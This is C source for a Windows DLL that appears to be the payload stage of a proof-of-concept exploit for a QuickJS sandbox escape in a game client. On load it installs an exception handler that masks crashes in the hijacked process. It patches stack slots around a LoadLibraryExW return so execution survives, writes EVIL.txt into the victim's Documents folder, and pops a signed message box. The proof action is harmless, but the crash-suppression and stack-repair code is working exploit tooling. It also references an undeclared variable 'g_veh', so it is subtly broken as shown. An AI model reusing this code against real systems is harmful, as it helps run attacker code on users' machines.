// payload.c – proof payload DLL.

#include <windows.h>

#ifndef EVIL_TEXT_LINE1
#define EVIL_TEXT_LINE1 L"Proof of native code execution via the QuickJS sandbox escape."
#endif

/* FOLDERID_Documents {FDD39AD0-238F-46AF-ADB4-6C8548036928} */
static const GUID my_FOLDERID_Documents =
    { 0xFDD39AD0, 0x238F, 0x46AF, { 0xAD, 0xB4, 0x6C, 0x85, 0x48, 0x03, 0x69, 0x28 } };

typedef HRESULT (WINAPI *pSHGetKnownFolderPath)(
    const GUID *rfid, DWORD dwFlags, HANDLE hToken, PWSTR *ppszPath);
typedef void (WINAPI *pCoTaskMemFree)(LPVOID pv);

__declspec(dllexport) unsigned char evil_ret[16]  = { 0xC3 };
__declspec(dllexport) unsigned char evil_zero[16] = { 0 };

/* ======================= trace file (next to the DLL) ==================== */
static char g_tracepath[MAX_PATH + 32];

static char *append_str(char *out, const char *s)
{
    while (*s) *out++ = *s++;
    return out;
}

static char *append_u64(char *out, DWORD64 value)
{
    char digits[20];    /* enough for the largest 64-bit value */
    int count = 0;

    do {
        digits[count++] = (char)('0' + value % 10);
        value /= 10;
    } while (value);

    while (count) *out++ = digits[--count];
    return out;
}

static void trace(const char *tag, DWORD64 a, DWORD64 b)
{
    if (!g_tracepath[0]) return;

    HANDLE file = CreateFileA(g_tracepath, FILE_APPEND_DATA, 0, NULL, OPEN_ALWAYS,
                              FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE) return;

    char line[192];
    char *end = line;

    end = append_str(end, tag);
    *end++ = ' ';
    end = append_u64(end, a);
    *end++ = ' ';
    end = append_u64(end, b);
    *end++ = '\n';

    DWORD written;
    WriteFile(file, line, (DWORD)(end - line), &written, NULL);
    CloseHandle(file);
}

static void trace_init(HINSTANCE h)
{
    DWORD n = GetModuleFileNameA(h, g_tracepath, MAX_PATH);
    while (n > 0 && g_tracepath[n-1] != '\\') n--;
    if (n == 0 || n + 16 > sizeof(g_tracepath)) { g_tracepath[0] = 0; return; }
    static const char nm[] = "FIN_TRACE.txt";
    for (DWORD i = 0; i < sizeof(nm); i++) g_tracepath[n + i] = nm[i];
}

static LONG NTAPI evil_veh(PEXCEPTION_POINTERS ep)
{
    PEXCEPTION_RECORD er  = ep->ExceptionRecord;
    PCONTEXT          ctx = ep->ContextRecord;

    /* Only read access violations are candidates for a rescue. */
    if (er->ExceptionCode != STATUS_ACCESS_VIOLATION ||
        er->ExceptionInformation[0] != 0)              /* [0] == 0 -> read */
        return EXCEPTION_CONTINUE_SEARCH;

    HMODULE mainMod = GetModuleHandleW(NULL);
    if (!mainMod)
        return EXCEPTION_CONTINUE_SEARCH;

    const DWORD64 MAIN_MODULE_SPAN = 0x40000000ULL;    /* assumed max image size */
    const DWORD64 NEAR_NULL_LIMIT  = 0x10000;          /* bottom 64 KiB */

    DWORD64 faultAddr = er->ExceptionInformation[1];
    DWORD64 rax       = ctx->Rax;
    DWORD64 rip       = ctx->Rip;
    DWORD64 modBase   = (DWORD64)(uintptr_t)mainMod;

    /* Only rescue faults whose instruction lives in the main module. */
    if (rip < modBase || rip >= modBase + MAIN_MODULE_SPAN)
        return EXCEPTION_CONTINUE_SEARCH;

    unsigned raxLow = (unsigned)(rax & 0xffffffffULL);

    /* Load through rax (or rax+8) where rax holds a known sentinel value. */
    int launcherTail =
        (faultAddr == rax || faultAddr == rax + 8) &&
        (raxLow == 0 || rax == 0x89240101ULL || raxLow == 0x89240109);

    /* Fallback: any read fault into the bottom 64 KiB. */
    int nearNull = faultAddr < NEAR_NULL_LIMIT;

    if (!launcherTail && !nearNull)
        return EXCEPTION_CONTINUE_SEARCH;

    trace(launcherTail ? "VEH rescue (launcher tail) fa"
                       : "VEH rescue (near-null) fa",
          faultAddr, rax);
    ctx->Rax = (DWORD64)(uintptr_t)evil_zero;          /* 16 readable zero bytes */
    return EXCEPTION_CONTINUE_EXECUTION;
}

static int text_range(DWORD64 *lo, DWORD64 *hi)
{
    BYTE *base = (BYTE *)GetModuleHandleW(NULL);
    if (!base || *(WORD *)base != 'M' + ('Z' << 8)) return 0;
    LONG e_lfanew = *(LONG *)(base + 0x3c);
    BYTE *nth = base + e_lfanew;
    WORD nsec = *(WORD *)(nth + 6);
    WORD optsz = *(WORD *)(nth + 20);
    BYTE *sec = nth + 24 + optsz;
    for (int i = 0; i < nsec; i++, sec += 40) {
        if (*(DWORD *)(sec + 36) & 0x20000000 /*EXECUTE*/) {
            *lo = (DWORD64)(base + *(DWORD *)(sec + 12));
            *hi = *lo + *(DWORD *)(sec + 8);
            return 1;
        }
    }
    return 0;
}

/* VirtualQuery-safe, region-bounded stack scan. */
static int stk_readable(const void *p, unsigned long n)
{
    MEMORY_BASIC_INFORMATION mbi;
    BYTE *b = (BYTE *)p;
    if (!VirtualQuery(b, &mbi, sizeof(mbi))) return 0;
    if (mbi.State != MEM_COMMIT) return 0;
    if (mbi.Protect & (PAGE_GUARD | PAGE_NOACCESS)) return 0;
    /* n bytes must fit inside this same committed region */
    if ((BYTE *)mbi.BaseAddress + mbi.RegionSize < b + n) return 0;
    if (mbi.Protect & (PAGE_READWRITE | PAGE_WRITECOPY |
                       PAGE_EXECUTE_READWRITE | PAGE_EXECUTE_WRITECOPY))
        return 2; /* writable */
    return 1;     /* readable */
}

static void stack_fix(void)
{
    DWORD64 lo, hi;
    volatile DWORD64 probe = 0;
    BYTE *start = (BYTE *)&probe;
    if (!text_range(&lo, &hi)) { trace("NOSCANFIX (no text range)", 0, 0); return; }
    DWORD64 llx = (DWORD64)(uintptr_t)GetProcAddress(
        GetModuleHandleA("kernel32.dll"), "LoadLibraryExW");
    if (!llx) { trace("NOSCANFIX (no LLX)", 0, 0); return; }

    /* live bounds: the committed stack region containing this frame */
    MEMORY_BASIC_INFORMATION mbi;
    if (!VirtualQuery(start, &mbi, sizeof(mbi)) || mbi.State != MEM_COMMIT ||
        (mbi.Protect & (PAGE_GUARD | PAGE_NOACCESS))) {
        trace("NOSCANFIX (no stack region)", 0, 0); return;
    }
    BYTE *region_end = (BYTE *)mbi.BaseAddress + mbi.RegionSize;
    BYTE *hard_end = start + 0x10000;                 /* scan cap */
    if (region_end < hard_end) hard_end = region_end; /* but region-clamped  */

    for (BYTE *pp = start; pp + 0x58 <= hard_end; pp += 8) {
        DWORD64 *p = (DWORD64 *)pp;
        DWORD64 v1 = p[0];
        if (v1 < lo || v1 >= hi) continue;
        /* anchor derefs stay inside the module image, but verify anyway */
        if (!stk_readable((void *)(v1 - 6), 10)) continue;
        if (*(WORD *)(v1 - 6) != 0x15FF) continue;      /* call [rip+disp32] */
        LONG disp = *(LONG *)(v1 - 4);
        if (!stk_readable((void *)(v1 + disp), 8)) continue;
        if (*(DWORD64 *)(v1 + disp) != llx) continue;   /* unambiguous anchor */
        trace("ANCHOR v1", v1, (DWORD64)(uintptr_t)&p[0]);
        for (int j = 1; j <= 4; j++) {
            DWORD64 v2 = p[j];
            if (v2 < lo || v2 >= hi || v2 == v1) continue;
            /* the 3 fix writes land at p[j]+0x20..+0x38: writable + in region */
            if (stk_readable((BYTE *)&p[j] + 0x20, 0x20) != 2) continue;
            trace("FIX v2 slot", v2, (DWORD64)(uintptr_t)&p[j]);
            *(DWORD64 *)((BYTE *)&p[j] + 0x20) = v2;
            *(DWORD64 *)((BYTE *)&p[j] + 0x28) = v2;
            *(DWORD64 *)((BYTE *)&p[j] + 0x30) = v2;
            return;
        }
    }
    trace("NOSCANFIX (expected for aligned function-start entry)", 0, 0);
}

static int BuildProofPath(PWSTR dest, int cchDest, PCWSTR dir)
{
    int i = 0;
    if (dir != NULL) {
        while (dir[i] != L'\0') {
            if (i >= cchDest - 16) return 0;
            dest[i] = dir[i];
            i++;
        }
        if (i == 0 || (dest[i-1] != L'\\' && dest[i-1] != L'/')) {
            if (i >= cchDest - 16) return 0;
            dest[i++] = L'\\';
        }
    } else {
        if (cchDest < 16) return 0;
        dest[i++] = L'C'; dest[i++] = L':'; dest[i++] = L'\\';
    }
    dest[i++] = L'E'; dest[i++] = L'V'; dest[i++] = L'I'; dest[i++] = L'L';
    dest[i++] = L'.';  dest[i++] = L't';  dest[i++] = L'x'; dest[i++] = L't';
    dest[i] = L'\0';
    return i;
}

static BOOL WriteProofFile(PCWSTR path)
{
    static const WCHAR content[] =
        L"QJS Sandbox Escape RCE - proof file\r\n"
        L"==================================\r\n"
        EVIL_TEXT_LINE1 L"\r\n"
        L"Lucy Olbrich - 22/11/26\r\n"
        L"This file was written by payload.dll running with the victim user's privileges.\r\n";

    HANDLE h = CreateFileW(path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) return FALSE;
    DWORD written = 0;
    BOOL ok = WriteFile(h, content, (DWORD)(sizeof(content) - sizeof(WCHAR)),
                        &written, NULL);
    FlushFileBuffers(h);
    CloseHandle(h);
    return ok && written == sizeof(content) - sizeof(WCHAR);
}

/* the proof window
 * A single MessageBoxW on the worker thread: heading, signature, and the
 * proof-file path, with the information icon and an OK button. */

static const WCHAR g_head[]      = L"mcbe-qjs2shell";
static const WCHAR g_sig[]       = L"Lucy Olbrich - 22/11/26";
static const WCHAR g_pre[]       = L"Proof written to: ";
static WCHAR g_path[MAX_PATH + 8];          /* the ACTUAL written file path */
static HINSTANCE g_hinst;

static void ShowProofWindow(void)
{
    WCHAR text[MAX_PATH + 256];
    lstrcpyW(text, g_head);
    lstrcatW(text, L"\n\n");
    lstrcatW(text, g_sig);
    lstrcatW(text, L"\n\n");
    lstrcatW(text, g_pre);
    lstrcatW(text, g_path);

    trace("BOX shown tid", GetCurrentThreadId(), 0);
    MessageBoxW(NULL, text, L"OOPPSSS!",
                MB_OK | MB_ICONINFORMATION | MB_TOPMOST | MB_SETFOREGROUND);
    trace("BOX done tid", GetCurrentThreadId(), 0);
}

static DWORD WINAPI win_thread(LPVOID param)
{
    (void)param;
    ShowProofWindow();
    return 0;
}

static void RunPayload(void)
{
    WCHAR pathBuf[MAX_PATH + 8];
    PCWSTR dir = NULL;
    PWSTR known = NULL;

    HMODULE sh = LoadLibraryW(L"shell32.dll");
    if (sh != NULL) {
        pSHGetKnownFolderPath f = (pSHGetKnownFolderPath)(void *)
            GetProcAddress(sh, "SHGetKnownFolderPath");
        if (f != NULL && f(&my_FOLDERID_Documents, 0, NULL, &known) == S_OK && known != NULL)
            dir = known;
    }

    WCHAR upBuf[MAX_PATH + 8];
    if (dir == NULL) {
        DWORD n = GetEnvironmentVariableW(L"USERPROFILE", upBuf, MAX_PATH);
        if (n > 0 && n < MAX_PATH) {
            int m = (int)n;
            if (m + 12 < (int)(sizeof(upBuf)/sizeof(WCHAR))) {
                if (upBuf[m-1] != L'\\' && upBuf[m-1] != L'/') upBuf[m++] = L'\\';
                upBuf[m++] = L'D'; upBuf[m++] = L'o'; upBuf[m++] = L'c'; upBuf[m++] = L'u';
                upBuf[m++] = L'm'; upBuf[m++] = L'e'; upBuf[m++] = L'n'; upBuf[m++] = L't';
                upBuf[m++] = L's'; upBuf[m] = L'\0';
                dir = upBuf;
            }
        }
    }

    BOOL wrote = FALSE;
    if (BuildProofPath(pathBuf, (int)(sizeof(pathBuf)/sizeof(WCHAR)), dir))
        wrote = WriteProofFile(pathBuf);
    if (!wrote) {
        BuildProofPath(pathBuf, (int)(sizeof(pathBuf)/sizeof(WCHAR)), NULL);
        wrote = WriteProofFile(pathBuf);
    }
    trace("EVIL.txt wrote", wrote ? 1 : 0, 0);

    /* keep the ACTUAL written path for the window's path line */
    for (int i = 0; i < (int)(sizeof(g_path)/sizeof(WCHAR)); i++)
        g_path[i] = pathBuf[i];

    if (known != NULL) {
        HMODULE ole = GetModuleHandleW(L"ole32.dll");
        if (ole == NULL) ole = LoadLibraryW(L"ole32.dll");
        if (ole != NULL) {
            pCoTaskMemFree g = (pCoTaskMemFree)(void *)GetProcAddress(ole, "CoTaskMemFree");
            if (g != NULL) g(known);
        }
    }
}

/* Exported no-op so rundll32 has an entry point to call after load. */
__declspec(dllexport) void CALLBACK Entry(HWND hwnd, HINSTANCE hinst, LPSTR cmdline, int cmdshow)
{
    (void)hwnd; (void)hinst; (void)cmdline; (void)cmdshow;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpReserved)
{
    (void)lpReserved;
    switch (fdwReason) {
    case DLL_PROCESS_ATTACH:
        DisableThreadLibraryCalls(hinstDLL);
        g_hinst = hinstDLL;
        trace_init(hinstDLL);
        trace("DllMain pid", GetCurrentProcessId(), (DWORD64)(uintptr_t)hinstDLL);
        g_veh = AddVectoredExceptionHandler(1, evil_veh); /* FIRST: whole-attach cover */
        RunPayload();                    /* EVIL.txt into Documents            */
        stack_fix();                     /* VirtualQuery-bounded, cannot fault */
        CreateThread(NULL, 0, win_thread, NULL, 0, NULL); /* non-blocking custom window */
        break;
    default:
        break;
    }
    return TRUE;
}

/* freestanding memcpy for /NODEFAULTLIB builds */
void *memcpy(void *d, const void *s, size_t n)
{
    unsigned char *dd = d; const unsigned char *ss = s;
    while (n--) *dd++ = *ss++;
    return d;
}
